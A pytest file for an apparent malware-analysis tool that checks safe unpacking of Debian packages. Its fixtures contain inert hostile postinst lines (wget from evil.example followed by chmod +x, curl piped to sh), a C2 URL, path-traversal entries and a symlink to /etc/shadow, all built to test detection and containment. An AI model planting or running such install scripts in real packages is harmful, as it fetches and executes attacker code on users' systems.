"""Safe .deb unpacking: parsing, install-script indicators, hostile input."""
import gzip
import io
import lzma
import tarfile

import pytest

from malhound import unpack
from malhound.unpack import sniff, unpack_bytes
from tests.test_elf import make_elf32_arm


def _tar(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for e in entries:
            name, data = e[0], e[1]
            ti = tarfile.TarInfo(name)
            kind = e[2] if len(e) > 2 else "file"
            if kind == "symlink":
                ti.type = tarfile.SYMTYPE
                ti.linkname = data
                tf.addfile(ti)
                continue
            ti.size = len(data)
            ti.mode = 0o755
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def _ar(members):
    out = b"!<arch>\n"
    for name, body in members:
        hdr = (name.ljust(16)[:16] + "0".ljust(12) + "0".ljust(6)
               + "0".ljust(6) + "100644".ljust(8)
               + str(len(body)).ljust(10) + "`\n").encode()
        out += hdr + body + (b"\n" if len(body) & 1 else b"")
    return out


def make_deb(control_files, data_files, data_ext="gz"):
    comp = {"gz": gzip.compress, "xz": lzma.compress}[data_ext]
    return _ar([
        ("debian-binary", b"2.0\n"),
        ("control.tar.gz", gzip.compress(_tar(control_files))),
        (f"data.tar.{data_ext}", comp(_tar(data_files)))])


CONTROL = (b"Package: demo\nVersion: 1.0\nArchitecture: armhf\n"
           b"Maintainer: Someone <a@b.example>\nDescription: demo\n x\n")


def test_sniff_deb():
    d = make_deb([("./control", CONTROL)], [("./usr/bin/x", b"hi")])
    assert sniff(d) == "deb"
    assert sniff(_ar([("other", b"x")])) == "ar"


def test_deb_walks_elf_control_and_scripts(tmp_path):
    d = make_deb(
        [("./control", CONTROL),
         ("./postinst", b"#!/bin/sh\nwget http://evil.example/x -O /tmp/x\n"
                        b"chmod +x /tmp/x\n")],
        [("./usr/bin/tool", make_elf32_arm()),
         ("./etc/readme", b"see http://c2.example/a")], data_ext="xz")
    r = unpack_bytes("pkg.deb", d, tmp_path / "out")
    tree = r["tree"]
    assert tree["kind"] == "deb"
    assert tree["deb"]["control"]["Package"] == "demo"
    assert tree["deb"]["control"]["Architecture"] == "armhf"
    kids = {c["name"]: c for c in tree["children"]}
    elf = kids["pkg.deb!data/usr/bin/tool"]
    assert elf["kind"] == "elf" and elf["elf"]["machine"] == "arm"
    post = kids["pkg.deb!control/postinst"]
    assert post["install_script"] is True
    assert {"download", "chmod_exec", "tmp_path"} <= set(
        post["script_indicators"])
    assert "http://c2.example/a" in str(r["iocs_merged"])
    # extracted files are flat inert copies inside outdir only
    for f in (tmp_path / "out").iterdir():
        assert "/" not in f.name and f.parent == tmp_path / "out"


def test_unsafe_paths_and_links_are_recorded_never_written(tmp_path):
    d = make_deb(
        [("./control", CONTROL)],
        [("../../etc/evil", b"x"), ("/abs/path", b"y"),
         ("./usr/lnk", "/etc/shadow", "symlink")])
    out = tmp_path / "out"
    r = unpack_bytes("p.deb", d, out)
    assert any("unsafe path" in x for x in r["limitations"])
    kinds = [c["kind"] for c in r["tree"]["children"]]
    assert "symlink" in kinds
    link = [c for c in r["tree"]["children"] if c["kind"] == "symlink"][0]
    assert link["unsafe_link"] is True
    assert not (tmp_path / "etc").exists()
    assert not (tmp_path.parent / "etc" / "evil").exists()
    written = list(out.iterdir()) if out.exists() else []
    assert all(w.parent == out for w in written)


def test_broken_zstd_member_is_reported_not_silently_skipped():
    """A zstd member that will not decode is listed as not analysed with
    the reason, and never quietly dropped (the old hard-coded "zstd is not
    supported" is gone; a real Debian 12 .deb now opens - see
    test_zstd.py)."""
    d = _ar([("debian-binary", b"2.0\n"),
             ("control.tar.zst", b"\x28\xb5\x2f\xfd" + b"\0" * 20),
             ("data.tar.zst", b"\x28\xb5\x2f\xfd" + b"\0" * 20)])
    r = unpack_bytes("z.deb", d, None)
    na = r["tree"]["deb"]["not_analysed"]
    assert len(na) == 2 and "zstd" in na[0]["reason"]
    assert any("control.tar.zst" in x for x in r["limitations"])
    assert any("data.tar.zst" in x for x in r["limitations"])


def test_decompression_bomb_is_capped(monkeypatch):
    monkeypatch.setattr(unpack, "MAX_DEB_UNCOMPRESSED", 10_000)
    d = make_deb([("./control", CONTROL)],
                 [("./big", b"\0" * 2_000_000)])
    r = unpack_bytes("b.deb", d, None)
    assert any("decompression bomb" in x or "size cap" in x
               for x in r["limitations"])


def test_entry_cap(monkeypatch):
    monkeypatch.setattr(unpack, "MAX_TAR_ENTRIES", 5)
    d = make_deb([("./control", CONTROL)],
                 [(f"./f{i}", b"x") for i in range(50)])
    r = unpack_bytes("c.deb", d, None)
    assert any("entry cap" in x for x in r["limitations"])


def test_truncated_and_garbage_deb_never_raise():
    import random
    d = make_deb([("./control", CONTROL)],
                 [("./a", make_elf32_arm())])
    rng = random.Random(5)
    for _ in range(300):
        b = bytearray(d)
        for _ in range(rng.randint(1, 5)):
            b[rng.randrange(len(b))] = rng.randrange(256)
        if rng.random() < 0.4:
            b = b[:rng.randrange(8, len(b))]
        unpack_bytes("f.deb", bytes(b), None)


@pytest.mark.skipif(__import__("shutil").which("dpkg-deb") is None,
                    reason="dpkg-deb not available")
def test_real_dpkg_built_deb(tmp_path):
    import subprocess
    root = tmp_path / "pkg"
    (root / "DEBIAN").mkdir(parents=True)
    (root / "usr/bin").mkdir(parents=True)
    (root / "DEBIAN/control").write_text(
        "Package: t\nVersion: 1\nArchitecture: all\nMaintainer: x <x@y.z>\n"
        "Description: t\n")
    (root / "usr/bin/t").write_bytes(make_elf32_arm())
    deb = tmp_path / "t.deb"
    subprocess.run(["dpkg-deb", "--build", "-Znone", str(root), str(deb)],
                   check=True, capture_output=True)
    r = unpack_bytes("t.deb", deb.read_bytes(), None)
    assert r["tree"]["deb"]["control"]["Package"] == "t"
    assert any(c["kind"] == "elf" for c in r["tree"]["children"])


def test_deb_sample_through_static_pipeline_and_audit(tmp_path):
    import threading
    from malhound.analysis.static_analysis import run_static_analysis
    from malhound.audit import audit_investigation
    from malhound.db import Store
    from malhound.jobs import JobContext
    from malhound.samples import import_sample
    store = Store(tmp_path / "data")
    inv = store.create_investigation("d")
    f = tmp_path / "p.deb"
    f.write_bytes(make_deb(
        [("./control", CONTROL), ("./postinst", b"curl http://x.example|sh")],
        [("./usr/bin/t", make_elf32_arm())]))
    sid = import_sample(store, inv, f)
    assert store.get_sample(sid)["detected_type"] == "deb"
    ctx = JobContext(store, store.job_create("static", "sample", sid),
                     threading.Event())
    run_static_analysis(store, ctx, sid)
    fnd = [x for x in store.findings_for(sid) if x["kind"] == "deb_package"]
    assert len(fnd) == 1
    d = fnd[0]["data"]
    assert d["control"]["Package"] == "demo"
    scripts = [c for c in d["contents"] if c.get("install_script")]
    assert scripts and "encoded_exec" in scripts[0]["script_indicators"]
    sm = audit_investigation(store, inv)["samples"][0]
    cov = {c["stage"]: c["state"] for c in sm["coverage"]}
    assert cov["structure"] == "present"
    store.close()


def test_report_renders_elf_and_deb(tmp_path):
    import threading
    from malhound.analysis.static_analysis import run_static_analysis
    from malhound.db import Store
    from malhound.jobs import JobContext
    from malhound.report.report import render_html
    from malhound.samples import import_sample
    store = Store(tmp_path / "data")
    inv = store.create_investigation("r")
    for name, blob in (("a.elf", make_elf32_arm()),
                       ("p.deb", make_deb(
                           [("./control", CONTROL),
                            ("./postinst", b"wget http://x.example/y")],
                           [("./t", make_elf32_arm())]))):
        f = tmp_path / name
        f.write_bytes(blob)
        sid = import_sample(store, inv, f)
        ctx = JobContext(store, store.job_create("static", "sample", sid),
                         threading.Event())
        run_static_analysis(store, ctx, sid)
    dest = tmp_path / "r.html"
    render_html(store, inv, str(dest))
    html = dest.read_text()
    assert "ELF 32-bit little-endian, machine arm" in html
    assert "Debian package (static inventory)" in html
    assert "install script; indicators: download" in html
    store.close()
